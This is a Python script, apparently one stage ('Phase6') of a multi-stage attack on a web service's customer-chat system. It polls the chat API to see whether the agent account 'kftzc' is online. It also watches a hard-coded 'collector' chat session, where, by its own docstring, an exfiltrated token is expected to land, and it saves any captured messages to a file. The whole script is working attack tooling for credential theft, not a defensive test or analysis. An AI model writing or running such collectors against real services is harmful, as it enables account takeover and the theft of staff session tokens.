# -*- coding: utf-8 -*-
"""Phase6: background monitor - watch kftzc chat presence and our collector session for exfiltrated token."""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

COL = "pz2026_wbxscol_%40xk5520"
DURATION = int(sys.argv[1]) if len(sys.argv) > 1 else 1500
t0 = time.time()
log_path = "monitor.log"
last_state = None
while time.time() - t0 < DURATION:
    ts = time.strftime("%H:%M:%S", time.gmtime())
    line = {"t": ts}
    try:
        r = c.send("GET", "/api/chat/verify-agent?agentAccount=kftzc")
        j = c.jbody(r) or {}
        d = j.get("data") or {}
        line["kftzc_online"] = d.get("isOnline")
        time.sleep(0.8)
        r2 = c.send("GET", "/api/chat/messages?sessionId=%s&viewerType=customer" % COL)
        j2 = c.jbody(r2) or {}
        msgs = j2.get("data") or []
        line["collector_count"] = len(msgs)
        if len(msgs) > 1:
            line["FOUND"] = [m.get("content") for m in msgs[1:]]
            with open("monitor.log", "a", encoding="utf-8") as f:
                f.write(json.dumps(line, ensure_ascii=False) + "\n")
            print(json.dumps(line, ensure_ascii=False), flush=True)
            open("collector_hit.json", "w", encoding="utf-8").write(json.dumps(msgs, ensure_ascii=False, indent=1))
            break
    except Exception as e:
        line["err"] = repr(e)[:120]
    state = line.get("kftzc_online")
    if state != last_state or line.get("collector_count", 1) != 1:
        with open(log_path, "a", encoding="utf-8") as f:
            f.write(json.dumps(line, ensure_ascii=False) + "\n")
        print(json.dumps(line, ensure_ascii=False), flush=True)
        last_state = state
    time.sleep(30)
print("monitor end", flush=True)
